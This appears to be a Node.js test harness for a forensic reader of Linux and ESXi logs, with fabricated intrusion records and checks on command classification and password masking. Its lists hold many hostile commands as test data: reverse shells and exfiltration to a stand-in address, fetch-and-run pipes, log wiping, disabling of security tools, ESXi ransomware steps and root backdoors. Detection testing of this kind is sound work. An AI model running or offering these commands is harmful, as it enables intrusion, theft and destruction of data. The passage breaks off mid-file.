// Runs docs/evidence/linux.js in Node on made-up Linux and ESXi records and prints what it read, as JSON.
// tests/test_evidence_linux.py reads it. Every name and address is made up, and an attack is only its text in a log.
// Usage: node evidence_linux.js <repo> read      every kind of file, and files that are not one
//        node evidence_linux.js <repo> signs     what each command is taken for, ordinary ones too, and what is hidden
//        node evidence_linux.js <repo> look      opening one file
//        node evidence_linux.js <repo> damaged   cut short, scrambled and hostile files, and pieces of every size
//        node evidence_linux.js <repo> large     long logs, and long commands made to be slow
//        node evidence_linux.js <repo> make <folder>   writes the two made-up machines below, for the next one
//        node evidence_linux.js <repo> open <file on disk>=<path it was dropped with> ...   the whole way through the worker
const path = require("path"), fs = require("fs");
const [root, what, ...rest] = process.argv.slice(2);
if (+process.versions.node.split(".")[0] < 20) process.exit(3);
global.window = {};
require(path.resolve(root, "docs", "evidence", "linux.js"));
require(path.resolve(root, "docs", "evidence", "linux.make.js"));
// As the worker gets them: from their text alone.
const R = new Function("return (" + window.TRAWL_READERS.linux.toString() + ")()")();
const M = new Function("return (" + window.TRAWL_MAKERS.linux.toString() + ")()")();
const S = "S3CR3T-NEVER-SHOWN", T = Date.parse("2026-03-13T23:41:00Z") / 1000, enc = new TextEncoder(), OUT = "203.0.113.66";
const print = (v) => process.stdout.write(JSON.stringify(v), () => process.exit(0));
const place = (name, folder = "var\\log", more = {}) => ({ path: folder.replace(/\\/g, "/") + "/" + name, folder, name, size: 0, user: "", created: 0, modified: T + 86400, ...more });
const lines = (...l) => enc.encode(l.join("\n") + "\n");

// What is worth a look, by the sign it is given, and commands of an ordinary day beside it.
const TELL = {
 "wipe": ["rm -rf / --no-preserve-root","rm -rf --no-preserve-root /","dd if=/dev/zero of=/dev/sda bs=1M"],
 "spawn": ["python3 -c 'import pty; pty.spawn(\"/bin/bash\")'","find . -exec /bin/sh \\; -quit","awk 'BEGIN {system(\"/bin/sh\")}'","vim -c ':!/bin/sh'","script -qc /bin/bash /dev/null"],
 "backdated": ["touch -r /bin/ls /usr/lib/systemd/system/x.service","touch -d '2019-01-01' /usr/bin/.x","touch -t 202001010000 /etc/systemd/system/x.service"],
 "esxi-stop": ["esxcli vm process kill --type=force --world-id=12345","vim-cmd vmsvc/power.off 12","esxcli --formatter=csv --format-param=fields==\"WorldID,DisplayName\" vm process list | awk -F ',' '{system(\"esxcli vm process kill -t force -w \" $1)}'","ps | grep vmx | awk '{print $2}' | xargs kill -9","pkill -9 vmx-"],
 "esxi-encrypt": ["./ghettovcb_enc /vmfs/volumes/ds1","/tmp/encrypt /vmfs/volumes/datastore1 20","nohup ./enc -p /vmfs/volumes/ &","./locker --path /vmfs/volumes"],
 "esxi-wipe": ["rm -rf /vmfs/volumes/backup/vm01","rm -f /vmfs/volumes/ds1/vm/vm.vmdk","vmkfstools -U /vmfs/volumes/ds1/x.vmdk"],
 "esxi-snapshots": ["vim-cmd vmsvc/snapshot.removeall 4","for i in $(vim-cmd vmsvc/getallvms | awk '{print $1}'); do vim-cmd vmsvc/snapshot.removeall $i; done"],
 "esxi-package": ["esxcli software acceptance set --level=CommunitySupported","esxcli software vib install -v /tmp/x.vib --no-sig-check","esxcli software vib install --force -d /tmp/a.zip"],
 "esxi-guard": ["esxcli system settings kernel set -s execInstalledOnly -v FALSE","esxcli system settings advanced set -o /User/execInstalledOnly -i 0","esxcli network firewall unload","esxcli network firewall set --enabled false","esxcli network firewall set --default-action true","esxcli system auditrecords local disable","/etc/init.d/vmsyslogd stop","esxcli system syslog config set --loghost=''"],
 "esxi-open": ["vim-cmd hostsvc/enable_ssh","vim-cmd hostsvc/start_ssh","/etc/init.d/SSH start"],
 "esxi-list": ["esxcli vm process list","vim-cmd vmsvc/getallvms"],
 "reverse": ["bash -i >& /dev/tcp/203.0.113.66/443 0>&1","nc -e /bin/sh 203.0.113.66 4444","rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.66 4444 >/tmp/f","python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"203.0.113.66\",9001));os.dup2(s.fileno(),0);subprocess.call([\"/bin/sh\",\"-i\"])'","perl -e 'use Socket;$i=\"203.0.113.66\";socket(S,PF_INET,SOCK_STREAM,6);open(STDIN,\">&S\");exec(\"/bin/sh -i\");'","socat exec:'bash -li',pty tcp:203.0.113.66:4444","exec 5<>/dev/tcp/203.0.113.66/4444","php -r '$s=fsockopen(\"203.0.113.66\",4444);exec(\"sh <&3\");'","ncat 203.0.113.66 443 -c bash"],
 "coded": ["python3 -c 'import base64; exec(base64.b64decode(\"aWQK\"))'","python3 -c 'import base64; print(base64.b64decode(\"aWQK\").decode())' | sh","echo Y3VybCBodHRwOi8vZXhhbXBsZS5jb20vYSB8IHNo | base64 -d | bash","bash -c \"$(echo aWQK | base64 --decode)\"","python3 -c 'exec(__import__(\"base64\").b64decode(\"cHJpbnQoMSk=\"))'"],
 "miner": ["pkill -9 kdevtmpfsi; ./xmrig -o 203.0.113.9:3333","./xmrig -o pool.supportxmr.com:443 -u 4A --donate-level 1","/tmp/.x/a -o stratum+tcp://203.0.113.9:3333"],
 "tool": ["ls -la; ./linpeas.sh","grep -q x /etc/passwd || linpeas.sh -a","./linpeas.sh -a","/tmp/pspy64","python3 secretsdump.py -just-dc x"],
 "fetch-run": ["curl -s http://203.0.113.66/a.py | python3 -c 'import sys; exec(sys.stdin.read())'","curl http://203.0.113.66/a | sh -c 'cat | sh'","curl -fsSL http://203.0.113.66/a.sh | bash","wget -qO- http://203.0.113.66/a.sh | sudo sh","bash <(curl -s http://203.0.113.66/x)","sh -c \"$(curl -fsSL http://203.0.113.66/x)\"","cd /tmp; wget http://203.0.113.66/k; chmod +x k; ./k"],
 "logs": ["journalctl --vacuum-time=0","dd if=/dev/zero of=/var/log/wtmp","mv /var/log/auth.log /dev/null","sed -i '/203.0.113.66/d' /var/log/auth.log 2>/dev/null","find /var/log -type f -delete; find /srv -name '*.gz'","rm -rf /var/log/*","echo > /var/log/auth.log","> /var/log/wtmp","truncate -s 0 /var/log/syslog","cat /dev/null > /var/log/secure","shred -u /var/log/audit/audit.log","sed -i '/203.0.113.66/d' /var/log/auth.log","journalctl --vacuum-time=1s","find /var/log -type f -exec rm {} \\;","rm -f /var/log/shell.log","ln -sf /dev/null /var/log/lastlog","cp /dev/null /var/log/btmp"],
 "creds": ["curl -o /dev/null -F f=@/root/.ssh/id_rsa http://203.0.113.66/","cat ~/.aws/credentials 2>/dev/null","find / -name .netrc -type f -exec cat {} +","cat ~/.bash_history | grep pass > /tmp/loot","cat /etc/shadow","cp /etc/shadow /tmp/s","unshadow /etc/passwd /etc/shadow > h","curl http://169.254.169.254/latest/meta-data/iam/security-credentials/","cat /root/.ssh/id_rsa","cat ~/.aws/credentials","find / -name id_rsa 2>/dev/null"],
 "guard": ["sysctl -w kernel.randomize_va_space=0","sed -i 's/Storage=auto/Storage=none/' /etc/systemd/journald.conf","systemctl stop kesl","systemctl stop auditd && systemctl start nginx","auditctl -D","systemctl stop auditd","systemctl disable --now firewalld","service iptables stop","setenforce 0","sed -i 's/SELINUX=enforcing/SELINUX=disabled/' /etc/selinux/config","auditctl -e 0","auditctl -D","ufw disable","iptables -F","iptables -P INPUT ACCEPT","nft flush ruleset","killall falcon-sensor","apt-get remove -y wazuh-agent","aa-teardown","systemctl stop falcon-sensor.service"],
 "history": ["export HISTFILE=\"/dev/null\"","unset HISTFILE","export HISTFILE=/dev/null","HISTSIZE=0","export HISTFILESIZE=0","history -c","history -cw","set +o history","rm ~/.bash_history","rm -rf /root/.bash_history","ln -sf /dev/null ~/.bash_history","cat /dev/null > ~/.bash_history","> .bash_history"],
 "root": ["echo 'permit nopass sam' >> /etc/doas.conf","sed -i 's/env_reset/env_reset,timestamp_timeout=-1/' /etc/sudoers","echo 'auth sufficient pam_permit.so' >> /etc/pam.d/sshd","useradd -o -u 0 -g 0 -M sysd","usermod -aG sudo sam","usermod -aG wheel sam","adduser sam sudo","gpasswd -a sam docker","echo 'x:x:0:0:r:/root:/bin/bash' >> /etc/passwd","echo 'sam ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers","echo 'sam ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/90-x","esxcli system permission set --id=x -r Admin"],
 "account": ["chsh -s /bin/bash nobody","usermod -s /bin/bash www-data","useradd -m sam","passwd sam","esxcli system account add -i=svc -p=x -c=x","adduser sam"],
 "suid": ["chmod 4755 /tmp/.sh","chmod u+s /usr/bin/find","chmod +s /tmp/bash","setcap cap_setuid+ep /usr/bin/python3"],
 "key": ["echo 'ssh-ed25519 AAAA x' >> ~/.ssh/authorized_keys","echo ssh-rsa AAAA >> /etc/ssh/keys-root/authorized_keys","curl -o /root/.ssh/authorized_keys http://203.0.113.66/k","cat k.pub | tee -a /root/.ssh/authorized_keys"],
 "stay": ["(crontab -l; echo '* * * * * /tmp/x') | crontab -","crontab /tmp/c","echo '* * * * * root /tmp/x' > /etc/cron.d/x","cp x.service /etc/systemd/system/x.service","echo /lib/x.so > /etc/ld.so.preload","insmod rk.ko","echo 'nohup /tmp/x &' >> ~/.bashrc","echo x >> /etc/rc.local","echo '/bin/x' >> /etc/rc.local.d/local.sh"],
 "locked": ["chattr -ia /etc/passwd","chattr -R -ia /root/.ssh","chattr +i /etc/cron.d/x","chattr -R +ia /tmp/x "],
 "sent": ["curl -d @/etc/passwd http://203.0.113.66/","rclone copy /srv/files remote:x","curl -T /tmp/a.tgz https://transfer.sh/a","curl -F 'file=@/tmp/a.tgz' https://203.0.113.66/u","scp /tmp/a.tgz user@203.0.113.66:/x","aws s3 cp /srv/a.tgz s3://x/"],
 "tunnel": ["kill -9 12; chisel client 203.0.113.66:8000 R:socks","ssh -fNR 9999:127.0.0.1:22 a@203.0.113.66","ssh -D 1080 a@203.0.113.66","./chisel client 203.0.113.66:8080 R:socks","ngrok tcp 22"],
 "tmp-run": ["LD_PRELOAD=/tmp/x.so ls","cp /bin/sh /tmp/crond","chmod +x /tmp/a","chmod 755 /dev/shm/x","chmod 777 /tmp/enc","/tmp/a -d","bash /tmp/a.sh","cd /tmp && ./a"],
};
const QUIET = ["systemctl stop rsyslog && systemctl start rsyslog","passwd -l root","auditctl -D && augenrules --load","echo \"$X\" | base64 -d > ~/.kube/config","curl -s https://example.com/c -o ~/.kube/config","curl -s http://localhost:8080/status | python3 -m json.tool","curl -s https://example.com/list | perl -ne 'print if /x/'","python3 -c 'import base64,sys; print(base64.b64decode(sys.argv[1]))' aGVsbG8=","sed -i 's#/var/log/app#/srv/log/app#' /etc/app.conf","find /var/log -name '*.gz' -delete","journalctl --vacuum-time=7d","mv /var/log/nginx/access.log /srv/old/","ps aux | egrep 'xmrig|kinsing'","ps aux; grep xmrig /srv/list","chattr -i /etc/resolv.conf","touch -r reference.txt copy.txt","touch -d '1 hour ago' /srv/stamp","sysctl -w kernel.randomize_va_space=2","curl -d @body.json http://localhost:9200/x","echo 'auth required pam_google_authenticator.so' >> /etc/pam.d/sshd","dd if=debian.iso of=/dev/sdb bs=4M","find . -name '*.sh' -exec sh {} +","script -a session.txt","LD_PRELOAD=/usr/lib/libjemalloc.so.2 redis-server","chsh -s /bin/zsh sam","ls -la","cd /var/log","tail -f /var/log/auth.log","less /var/log/syslog","ls -l /etc/shadow","apt update && apt upgrade -y","systemctl restart nginx","systemctl status auditd","systemctl start firewalld","chmod 644 /etc/nginx/nginx.conf","chmod +x deploy.sh","chmod 2775 /srv/share","chmod 1777 /tmp","chmod -R 755 /var/www/html","vim /etc/hosts","crontab -l","crontab -e","curl https://example.com/api","curl -O https://example.com/a.tar.gz","wget https://example.com/a.tar.gz","git clone https://example.com/a.git","history","history | grep ssh","echo hello > out.txt","rm /var/log/nginx/access.log.3.gz","rm -f old.log","find /var/log -name '*.gz' -mtime +30 -delete","journalctl -u nginx","journalctl --vacuum-time=30d","journalctl --vacuum-size=500M","ssh root@10.0.0.4","ssh -p 2222 sam@example.com","scp a.txt sam@10.0.0.4:/tmp/","rsync -av /srv/ backup@10.0.0.5:/srv/","mysqldump shop > /backup/shop.sql","docker ps","docker compose up -d","iptables -L -n","iptables -A INPUT -p tcp --dport 443 -j ACCEPT","ufw allow 443","ufw status","esxcli network firewall ruleset list","esxcli system version get","esxcli software vib list","esxcli software vib update -d /vmfs/volumes/ds1/patch.zip","esxcli network ip interface list","vim-cmd hostsvc/maintenance_mode_enter","ls /vmfs/volumes","ls /tmp","rm /tmp/a.txt","kill 1234","pkill xmrig","grep -r stratum .","apt install clamav","apt remove nano","echo aGVsbG8= | base64 -d","base64 file.bin > file.b64","sudo -i","su -","id root","python3 manage.py runserver","tar czf /backup/www.tgz /var/www","export HISTSIZE=10000","HISTFILESIZE=20000","HISTTIMEFORMAT='%F '","nc -zv 10.0.0.4 22","nc -l 9000","lsattr /etc/passwd","chattr -i /etc/resolv.conf","getent passwd","grep sam /etc/passwd","cat /etc/passwd","passwd -S sam","cat ~/.ssh/id_rsa.pub","ssh-keygen -t ed25519","ssh-copy-id sam@10.0.0.4","cat ~/.ssh/authorized_keys","nano /etc/crontab","aws s3 ls","aws s3 cp s3://x/a.tgz .","rclone listremotes","service ssh restart","echo 1 > /proc/sys/net/ipv4/ip_forward","logger hello","make && sudo make install","npm run build","node server.js","cat a | sh -n","man shred","ps aux | grep sshd","sed -i 's/a/b/' /etc/nginx/nginx.conf"];
// Commands with a password or key in them, and commands that only look as if they had one.
const HIDE = ["echo 'root:"+S+"' | chpasswd","echo root:"+S+" | sudo chpasswd","printf 'a:"+S+"\\n' | /usr/sbin/chpasswd","chpasswd <<< 'root:"+S+"'","useradd -m -p "+S+" sam","usermod --password "+S+" sam","useradd -p '$6$salt$"+S.replace(/-/g,"")+"' sam","openssl passwd -1 "+S,"openssl passwd -6 -salt xy "+S,"sshpass -p "+S+" ssh a@10.0.0.4","sshpass -p"+S+" ssh a@10.0.0.4","mysql -u root -p"+S+" shop","mysqldump -uroot -p'"+S+"' shop","mysql --password="+S,"esxcli system account add -i=x -p="+S+" -c="+S,"esxcli system account set --id=root --password="+S+" --password-confirmation="+S,"esxcli system account add -d x -i x -p "+S+" -c "+S,"curl -u sam:"+S+" https://example.com","curl https://sam:"+S+"@example.com/a","export AWS_SECRET_ACCESS_KEY="+S,"aws configure set aws_secret_access_key "+S,"echo "+S+" | sudo -S id","echo "+S+" | su - root","smbclient //10.0.0.4/x -U sam%"+S,"python3 secretsdump.py corp/sam:"+S+"@10.0.0.4","redis-cli -a "+S+" keys","docker login -u sam -p "+S,"echo "+S+" | docker login --password-stdin","ldapsearch -x -D cn=a -w "+S+" -b dc=x","zip -P "+S+" a.zip b","PGPASSWORD="+S+" psql","mysql -e \"create user a identified by '"+S+"'\"","htpasswd -b /etc/x sam "+S,"wget --password="+S+" ftp://x","curl -H 'Authorization: Bearer "+S+"' https://example.com","hydra -l root -p "+S+" ssh://10.0.0.4","rclone config create x mega user a pass "+S,"net rpc user -U sam%"+S+" -S 10.0.0.4","mount -t cifs //a/b /mnt -o username=a,password="+S,"sudo passwd --stdin sam <<< "+S,"echo "+S+" | passwd --stdin sam","TOKEN="+S+" ./a","git clone https://oauth2:"+S+"@example.com/a.git","kubectl create secret generic a --from-literal=password="+S,"openssl enc -aes-256-cbc -k "+S+" -in a","openssl enc -aes-256-cbc -pass pass:"+S+" -in a","vault login "+S,"mongo -u a -p "+S,"mongosh 'mongodb://a:"+S+"@10.0.0.4/x'","evil-winrm -i 10.0.0.4 -u a -p "+S, "nxc smb 10.0.0.4 -u a -p "+S, "gpg --batch --passphrase "+S+" a.gpg","echo -e \""+S+"\\n"+S+"\" | passwd sam","xfreerdp /u:a /p:"+S+" /v:10.0.0.4","mysql -u root -p "+S.slice(0,0)+"shop","7z a -p"+S+" a.7z b","tar c a | gpg -c --passphrase="+S,"ssh-keygen -N "+S+" -f k"];
const KEEP = ["tar czf - /srv | ssh a@10.0.0.4 'cat > /x'","ls -p /a /b","mkdir -p /srv/x","ssh -p 2222 a@b","docker run -p 80:80 nginx","cp -p a b","zip -r a.zip b","mysql -u root -p shop","useradd -m -s /bin/bash sam","echo hello | tee a","ps -p 12"];

const RUN = [{ t: T, run: ["cat", "/etc/shadow"], uid: 1000, as: 0, who: "deploy" }, { t: T + 1, run: ["bash", "-c", "curl -s http://203.0.113.66/a | sh"], uid: 0 }, { t: T + 2, run: ["ls", "-la"], uid: 1000 }, { t: T + 3, run: ["mysql", "-u", "root", "-p" + S, "shop"], uid: 0 },
  { t: T + 4, wrong: "root", ip: OUT }, { t: T + 5, in: "deploy", ip: OUT }, { t: T + 6, sudo: "systemctl stop auditd", uid: 1000, who: "deploy" }, { t: T + 7, made: "sysd" }, { t: T + 8, say: "MAC_STATUS", more: "enforcing=0 old_enforcing=1 auid=0 ses=1" }, { t: T + 9, say: "MAC_STATUS", more: "enforcing=1 old_enforcing=0 auid=0 ses=1" },
  { t: T + 10, say: "CONFIG_CHANGE", more: "op=set audit_enabled=0 old=1 auid=0 ses=1 res=1" }, { t: T + 11, say: "SERVICE_STOP", more: "pid=1 uid=0 auid=4294967295 ses=4294967295 msg='unit=firewalld comm=\"systemd\" exe=\"/usr/lib/systemd/systemd\" hostname=? addr=? terminal=? res=success'" },
  { t: T + 12, run: ["cat", "/root/nothing"], failed: true, uid: 1000 }];
const SHUTDOWN = Array.from({ length: 20 }, (_, i) => ({ t: T + i, say: "SERVICE_STOP", more: `pid=1 uid=0 auid=4294967295 ses=4294967295 msg='unit=${i === 9 ? "auditd" : "service" + i} comm="systemd" exe="/usr/lib/systemd/systemd" hostname=? addr=? terminal=? res=success'` }));
const SIGNIN = [{ t: T - 300, wrong: "root", ip: OUT, times: 3, every: 2 }, { t: T - 200, wrong: "oracle", ip: OUT, unknown: true }, { t: T, in: "deploy", ip: OUT }, { t: T + 5, in: "sam", ip: "10.0.0.4", key: true },
  { t: T + 20, sudo: "/usr/bin/systemctl stop auditd", who: "deploy" }, { t: T + 21, sudo: "/usr/bin/mysql -uroot -p" + S + " shop", who: "deploy" }, { t: T + 30, made: "sysd", uid: 0, gid: 0 }, { t: T + 31, made: "nginx", uid: 998, gid: 998, shell: "/usr/sbin/nologin" }, { t: T + 32, group: "sudo", who: "sam" }, { t: T + 33, group: "video", who: "sam" },
  { t: T + 40, say: "su[901]: (to root) deploy on pts/0" }, { t: T + 41, say: "su[902]: FAILED SU (to root) sam on pts/1" }, { t: T + 42, say: "sudo:      sam : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/sam ; USER=root ; COMMAND=/usr/bin/id" }, { t: T + 43, say: "passwd[903]: pam_unix(passwd:chauthtok): password changed for sam" },
  { t: T + 44, say: "sshd[950]: message repeated 4 times: [ Failed password for root from 198.51.100.23 port 40000 ssh2]" }, { t: T + 45, say: "CRON[811]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)" }];
const YEAR = Date.parse("2025-12-31T23:50:00Z") / 1000;
const FILES = {
  auth: [place("auth.log"), M.auth({ entries: SIGNIN })], secureNew: [place("secure"), M.auth({ style: "new", zone: -330, entries: SIGNIN })], esxiAuth: [place("auth.log", "var\\run\\log"), M.auth({ style: "esxi", entries: SIGNIN.slice(0, 3) })],
  newYear: [place("auth.log.1", undefined, { modified: YEAR + 86400 * 5 }), M.auth({ entries: [{ t: YEAR - 86400 * 40, in: "sam", ip: "10.0.0.4" }, { t: YEAR, in: "sam", ip: "10.0.0.5" }, { t: YEAR + 1200, in: "sam", ip: "10.0.0.6" }] })],
  twoYears: [place("auth.log", undefined, { modified: YEAR + 86400 * 370 }), M.auth({ entries: [{ t: YEAR - 86400 * 20, in: "sam", ip: "10.0.0.4" }, { t: YEAR + 3600, in: "sam", ip: "10.0.0.5" }, { t: YEAR + 86400 * 100, say: "CRON[1]: x" }, { t: YEAR + 86400 * 90, say: "CRON[1]: a clock put right" }, { t: YEAR + 86400 * 369, say: "CRON[1]: x" }] })],
  noDate: [place("auth.log", undefined, { modified: 0 }), M.auth({ entries: SIGNIN })],
  audit: [place("audit.log", "var\\log\\audit"), M.audit({ entries: RUN })], shutdown: [place("audit.log", "var\\log\\audit"), M.audit({ entries: SHUTDOWN })],
  bash: [place(".bash_history", "root", { user: "root" }), M.history({ commands: ["uptime", { t: T, text: "wget -qO- http://203.0.113.66/a.sh | bash" }, { t: T + 9, text: "mysqldump -p" + S + " shop" }] })],
  plain: [place(".bash_history", "home\\sam", { user: "sam" }), M.history({ commands: [...Array.from({ length: 1500 }, (_, i) => (i === 3 ? "history -c" : "ls /srv/" + i)), "chattr +i /etc/cron.d/x", "export AWS_SECRET_ACCESS_KEY=" + S, "exit"] })],
  zsh: [place(".zsh_history", "home\\sam", { user: "sam" }), M.history({ shell: "zsh", commands: [{ t: T, text: "for i in 1 2; do\necho $i\ndone" }, { t: T + 5, text: "~/.x/xmrig -o stratum+tcp://203.0.113.9:3333" }] })],
  fish: [place("fish_history", "home\\sam\\.local\\share\\fish", { user: "sam" }), M.history({ shell: "fish", commands: [{ t: T, text: "sudo ufw disable" }, "pwd"] })],
  pastedKey: [place(".bash_history", "root", { user: "root" }), M.history({ commands: ["cat > k <<EOF", "-----BEGIN OPENSSH PRIVATE KEY-----", S + "A", S + "B", "-----END OPENSSH PRIVATE KEY-----", "EOF"] })],
  empty: [place(".bash_history", "root", { user: "root" }), lines("")],
  shell: [place("shell.log", "var\\run\\log"), M.shell({ entries: [{ t: T, text: "esxcli vm process list" }, { t: T + 5, text: "esxcli vm process kill --type=force --world-id=1234" }, { t: T + 9, text: "esxcli system account add -i=x -p=" + S + " -c=" + S }, { t: T + 12, text: "ls" }] })],
  shell8: [place("shell.log", "var\\run\\log"), M.shell({ level: "In(14)", entries: [{ t: T, text: "vim-cmd vmsvc/power.off 12" }] })],
  hostd: [place("hostd.log", "var\\run\\log"), lines(`2026-03-13T23:41:00.123Z info hostd[2099000] [Originator@6876 sub=Vimsvc.ha-eventmgr opID=1] Event 100 : User root@203.0.113.66 logged in as Mozilla/5.0`, `2026-03-13T23:41:01.123Z info hostd[2099000] [Originator@6876 sub=Vimsvc.ha-eventmgr] Event 101 : User vpxuser@10.0.0.2 logged in as VMware-client/8.0`,
    `2026-03-13T23:41:02.123Z warning hostd[2099000] [Originator@6876 sub=Vimsvc.ha-eventmgr] Event 102 : Cannot login root@203.0.113.66`, `2026-03-13T23:41:03.123Z info hostd[2099000] [Originator@6876 sub=Vimsvc.ha-eventmgr] Event 103 : Account backup was created on host esx01`)],
  vobd: [place("vobd.log", "var\\run\\log"), lines("2026-03-13T23:41:00.123Z: [GenericCorrelator] 100us: [vob.user.ssh.enabled] SSH access has been enabled.", "2026-03-13T23:41:00.124Z: [UserLevelCorrelator] 100us: [esx.audit.ssh.enabled] SSH access has been enabled.")],
};
const OTHER = { none: [place("auth.log"), new Uint8Array(0)], zeros: [place("auth.log"), new Uint8Array(5000)], binary: [place("audit.log"), Uint8Array.from({ length: 5000 }, (_, i) => (i * 7919) % 256)], words: [place("auth.log"), lines("These are only words.", "And more.")], json: [place("audit.log"), lines('{"a": 1}')], another: [place("kern.log"), lines("Mar 13 23:41:00 web01 kernel: x")] };

if (what === "read") {
  const results = {}, wide = [], secrets = [];
  for (const [name, [where, bytes]] of Object.entries(FILES)) {
    results[name] = R.read(bytes, where);
    const said = JSON.stringify(results[name]);
    if (said.includes(S)) secrets.push(name);
    const crlf = enc.encode(new TextDecoder().decode(bytes).replace(/\n/g, "\r\n"));
    if (JSON.stringify(R.read(crlf, where)) !== said && !/zsh/.test(name)) wide.push(name); // zsh ends a line with a backslash and nothing after it
  }
  print({ T, YEAR, results, secrets, lineEnds: wide, other: Object.fromEntries(Object.entries(OTHER).map(([k, [w, b]]) => [k, [R.read(b, w), k === "none" || k === "another" || k === "zeros" || k === "binary" ? R.look(b, w) : null]])),
    knows: ["var\\log\\auth.log", "auth.log.3.gz", "var\\log\\secure-20260301", "var\\log\\audit\\audit.log.4", "vmfs\\volumes\\5f-a\\log\\shell.1.gz", "root\\.bash_history", ".ash_history", "case\\var\\log\\hostd.log"].map((x) => R.knows(x)),
    not: ["users\\sam\\documents\\secure", "windows\\audit.log", "var\\log\\auth.log.txt", "home\\sam\\history", "var\\log\\apache2\\audit.log", "srv\\shell.log"].map((x) => R.knows(x)) });
} else if (what === "signs") {
  const wrong = [], leaks = [];
  for (const [sign, list] of Object.entries(TELL)) for (const c of list) { const got = R.judge(c).sign; if (got !== sign) wrong.push([sign, got, c]); }
  for (const c of QUIET) { const got = R.judge(c).sign; if (got) wrong.push(["", got, c]); }
  for (const c of HIDE) if (R.safe(c).includes(S) || R.safe(c).includes(S.replace(/-/g, ""))) leaks.push(R.safe(c));
  print({ wrong, leaks, changed: KEEP.filter((c) => R.safe(c) !== c), signs: Object.keys(TELL), told: Object.values(TELL).flat().length, quiet: QUIET.length, hidden: HIDE.length });
} else if (what === "look") {
  const out = {};
  for (const name of ["auth", "audit", "plain", "zsh", "shell", "pastedKey"]) {
    const [where, bytes] = FILES[name], s = R.look(bytes, where);
    const all = s.view({ limit: 1000, sort: "n", desc: false }), marked = s.view({ filters: { worth: ["Worth a look"] } }), found = s.view({ q: "SYSTEMCTL" });
    out[name] = { title: all.title, unit: all.unit, columns: all.columns.map((c) => c.id), total: all.total, first: all.rows[0].cells, notes: all.notes, marked: [marked.total, marked.filters], cells: marked.rows.slice(0, 4).map((r) => r.cells), found: found.total, odd: s.view({ offset: 1e9, limit: -5, sort: "x", filters: { worth: "x" } }).rows.length, leak: JSON.stringify([all, marked, found]).includes(S) };
  }
  print(out);
} else if (what === "damaged") {
  const failed = [], slow = [], uneven = [];
  let state = 7, runs = 0;
  const random = (n) => { state = (Math.imul(state, 1664525) + 1013904223) >>> 0; return state % n; };
  const run = (name, b, where, secret = false) => {
    runs++;
    const t = performance.now();
    try { const got = R.read(b, where), s = R.look(b, where); if (s) s.view({ q: "a" }); if (secret && JSON.stringify([got, s && s.view({ limit: 1000 })]).includes(S)) failed.push(name + ": a secret"); } catch (e) { failed.push(name + ": " + String(e && e.stack || e).slice(0, 200)); }
    if (performance.now() - t > 3000) slow.push([name, Math.round(performance.now() - t)]);
  };
  for (const [name, [where, bytes]] of Object.entries(FILES)) {
    const one = JSON.stringify(R.read(bytes, where));
    for (const [k, next] of [["1", () => 1], ["7", () => 7], ["odd", () => 1 + random(300)]]) { const o = R.open(where); for (let at = 0; at < bytes.length;) { const n = next(); o.push(bytes.subarray(at, at + n)); at += n; } if (JSON.stringify(o.end()) !== one) uneven.push(name + " " + k); }
    // Cut anywhere, a password is still not shown, unless the word that says what it is has gone with the rest.
    for (let i = 0; i < 25; i++) run(name + " cut", bytes.slice(0, 40 + random(bytes.length)), where, true);
    for (let i = 0; i < 40; i++) { const b = bytes.slice(); for (let k = 0; k < 1 + random(60); k++) b[random(b.length)] = random(256); run(name + " changed", b, where); }
    const n = Math.ceil(1e6 / Math.max(1, bytes.length)), many = new Uint8Array(n * bytes.length);
    for (let i = 0; i < n; i++) many.set(bytes, i * bytes.length);
    run(name + " again and again", many, where, true);
  }
  const long = (s) => enc.encode(s.repeat(Math.ceil(1e6 / s.length)));
  for (const name of ["auth", "audit", "bash", "zsh", "fish", "hostd"]) for (const [where] of [FILES[name]]) for (const s of ["a", " ", "\n", "\\\n", "\"", "=", ":", "0", "#1773445260\n", ": 1773445260:0;\\\n", "Mar 13 23:41:00 a sshd[1]: ", "Mar 13 23:41:00 a sudo: a : COMMAND=", "type=EXECVE msg=audit(1773445260.1:1): a0=\"a\" ", "2026-03-13T23:41:00Z shell[1]: [a]: ", "curl a | ", "- cmd: a\n"]) run(name + " " + JSON.stringify(s), long(s), where);
  print({ failed: failed.slice(0, 20), slow, uneven, runs });
} else if (what === "large") {
  const took = {}, time = (name, f) => { const t = performance.now(), v = f(); took[name] = Math.round(performance.now() - t); return v; };
  const line = (i) => { const t = new Date((T + i) * 1000).toISOString().slice(11, 19), d = i % 5; return `Mar ${13 + Math.floor((i + 85260) / 86400)} ${t} web01 ` + (d ? `sshd[${i}]: Failed password for root from 203.0.113.${i % 250} port 4${1000 + (i % 9000)} ssh2` : `sudo:   deploy : TTY=pts/0 ; PWD=/srv ; USER=root ; COMMAND=/usr/bin/systemctl restart app${i}`); };
  const text = Array.from({ length: 350000 }, (_, i) => line(i)).join("\n"), auth = enc.encode(text), where = place("auth.log", undefined, { modified: T + 400000 });
  const got = time("auth", () => R.read(auth, where)), s = time("index", () => R.look(auth, where));
  const found = time("search", () => s.view({ q: "restart app3000" }).total), typed = enc.encode(Array.from({ length: 300000 }, (_, i) => "ls /srv/" + i).join("\n")), hist = time("history", () => R.read(typed, place(".bash_history", "root")));
  // Every pattern on a command of 30,000 characters, made of the words that begin the patterns.
  const bits = ["a ", "; ", "|", "\"", "-p", "/tmp/", "curl ", "echo a |", "sudo -u ", "esxcli vm ", "base64 -d | ", "mysql -", "useradd -p", "smbclient -U a%", "find /var/log ", "> ", "ssh -", "$(", "systemctl stop a ", "openssl passwd ", "secretsdump a/b:", "sh -i ", "mkfifo ", "password ", "rm a ", "vmx | xargs ", "chmod ", "cd /tmp; ", "docker login -", "AAAA"];
  let worst = [0, ""];
  for (const a of bits) for (const b of ["", ...bits]) { const c = (a + b).repeat(30000).slice(0, 30000), t = performance.now(); R.judge(c); R.safe(c); const ms = performance.now() - t; if (ms > worst[0]) worst = [Math.round(ms), a + b]; }
  print({ size: auth.length, took, events: got.events.length, notes: got.notes, records: got.records, found, history: [hist.records, hist.lists[0].rows.length, hist.notes], worst });
} else if (what === "make") {
  // A Linux server somebody got in to by guessing, and an ESXi host whose machines were switched off. Each file with the
  // time it was last changed. Beside what the intruder did is what the people who work there do.
